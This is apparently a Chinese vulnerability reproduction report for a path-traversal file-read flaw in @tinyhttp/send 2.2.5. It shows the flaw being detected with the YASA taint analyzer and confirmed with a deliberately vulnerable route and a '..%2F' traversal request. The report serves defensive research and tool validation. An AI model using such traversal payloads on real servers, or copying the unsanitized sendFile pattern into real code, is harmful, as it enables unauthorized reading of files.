# 使用 YASA 复现 JavaScript CVE-2026-85722

> 其他复现报告：[CVE-2026-34523 / SillyTavern](CVE-2026-34523/README.md)、[CVE-2026-58192 / Appium](CVE-2026-58192/README.md)、[CVE-2026-79914 / NocoBase](CVE-2026-79914/README.md)、[CVE-2026-25895 / FUXA](CVE-2026-25895/README.md)

## 1. 漏洞背景

| 项目 | 内容 |
|---|---|
| 漏洞编号 | CVE-2026-85722 / GHSA-6j45-w2wp-gg6g |
| 类型 | 路径穿越 / 任意文件读取（CWE-23） |
| 目标项目 | [tinyhttp/tinyhttp](https://github.com/tinyhttp/tinyhttp)，复现时 2,914 Stars |
| 受影响包 | `@tinyhttp/send` 2.2.5，修复版本为 2.2.6 |
| 复现标签 | `@tinyhttp/send@2.2.5`，提交 `00260ebf2fa3f1e654347445cbdc7c67746815c3` |
| 官方修复提交 | [`65fa2f76313835ab5a5562c1a900f0760a7b60c2`](https://github.com/tinyhttp/tinyhttp/commit/65fa2f76313835ab5a5562c1a900f0760a7b60c2) |
| 漏洞公告 | https://github.com/tinyhttp/tinyhttp/security/advisories/GHSA-6j45-w2wp-gg6g |
| 问题位置 | `@tinyhttp/send/dist/sendFile.js` 的 `sendFile()` |

`@tinyhttp/send` 在调用 `res.sendFile()` 时，如果调用方没有传入 `root` 选项，会把路径原样交给文件读取逻辑，没有检查 `../`。应用因此可能将外部可控文件名拼到上传目录后传入 `res.sendFile()`，攻击者使用 `../` 即可读取上传目录之外的任意进程可读文件。

## 2. 复现组成

漏洞存在于 `@tinyhttp/send` 2.2.5 库代码中。为形成可运行的 HTTP 攻击面，本复现按照官方公告中的 PoC 模式建立最小应用：

```js
app.get('/vuln-sendfile', (req, res) => {
  const file = req.query.file || 'hello.txt'
  return res.sendFile(`${uploads}/${file}`)
})
```

应用的依赖固定如下：

```text
@tinyhttp/app 2.2.4
@tinyhttp/res 2.2.3
@tinyhttp/send 2.2.5（通过 package.json overrides 固定）
```

该应用是漏洞公开 PoC 的最小执行载体。漏洞根因位于 `@tinyhttp/send`，不在应用自身的路由代码中。

## 3. YASA 环境与扫描配置

- 操作系统：Windows
- YASA-Engine 基线：`eb812a9abfc8faf6fdb41627f3519aa7ce126201`，版本 0.3.3
- Node.js：v22.24.0
- 语言：JavaScript
- 分析器：`JavaScriptAnalyzer`
- 规则包：`taint-flow-javascript-default`
- RuleConfig：`resource/example-rule-config/rule_config_js.json`，未修改
- 自定义 source/sink：无

YASA 执行命令：

```powershell
node node_modules\tsx\dist\cli.mjs src\main.ts `
  --sourcePath C:\path\to\CVE-2026-85722\app `
  --language javascript `
  --analyzer JavaScriptAnalyzer `
  --checkerPackIds taint-flow-javascript-default `
  --ruleConfigFile resource\example-rule-config\rule_config_js.json `
  --report C:\path\to\CVE-2026-85722\evidence\report
```

## 4. YASA 检测结果

扫描摘要：

```text
Files analyzed                     : 1
Lines of code                      : 17
Sources marked                     : 6
Sinks matched                      : 6
Valid entrypoints                  : 3
Findings                           : 2
```

两条 finding 是同一条数据流由 `fullCallGraphMade` 与 `fullfileManagerMade` 两种入口产生的重复结果，核心污点流一致：

```text
app.js:10  SOURCE   const file = req.query.file || 'hello.txt'
app.js:10  Var Pass file
app.js:11  SINK     res.sendFile(`${uploads}/${file}`)
```

关键报告字段：

```text
SINK RULE: res.sendFile
SINK Attribute: NodejsPathTraversal
```

YASA 证明外部查询参数 `req.query.file` 未经净化进入 `res.sendFile()`。这对应公告中的漏洞触发模式，且扫描完全使用 YASA 自带规则。

## 5. 独立运行验证

启动最小应用：

```powershell
npm install
node app.js
```

正常访问上传目录中的文件：

```text
GET /vuln-sendfile?file=hello.txt
Response: this file is inside the uploads directory
```

传入 URL 编码的目录穿越序列：

```text
GET /vuln-sendfile?file=..%2Fsecret.txt
Response: YASA_CVE_2026_85722_SECRET_OUTSIDE_UPLOADS
```

`secret.txt` 位于 `uploads` 目录之外。运行结果证明应用成功读取了上传目录外的文件，与公告描述的任意文件读取一致。

## 6. 修复与验证边界

官方已在 `@tinyhttp/send` 2.2.6 修复。修复方向的直接证据是官方提交 `65fa2f76`：不再只在对传入 `root` 的路径分支中执行目录穿越检查，而是覆盖未指定 `root` 时传入的路径。

本报告确认：

1. `@tinyhttp/app` 使用受影响的 `@tinyhttp/send` 2.2.5；
2. 实际 HTTP 请求通过 `../` 读取了 uploads 目录外的文件；
3. YASA 自带规则对相同调用模式产生目标 `res.sendFile` finding；
4. finding 的 source、传播和 sink 与公开公告的漏洞模式一致。

本报告不把 YASA 的两条重复 finding 当作两个漏洞，最终按 **1 个 CVE/N-day** 提交。

## 7. 证据文件

- `app/`：最小复现应用及固定依赖；
- `evidence/yasa.log`：完整 YASA 控制台输出；
- `evidence/report/report.sarif`：原始 SARIF 结果；
- `evidence/dynamic-poc.json`：独立 HTTP 运行结果；
- `evidence/screenshot.png`：YASA 污点流和独立运行结果截图；
- `evidence/yasa.log` 中的 `analyze done` 与 `Findings: 2` 对应同一数据流的两种入口。
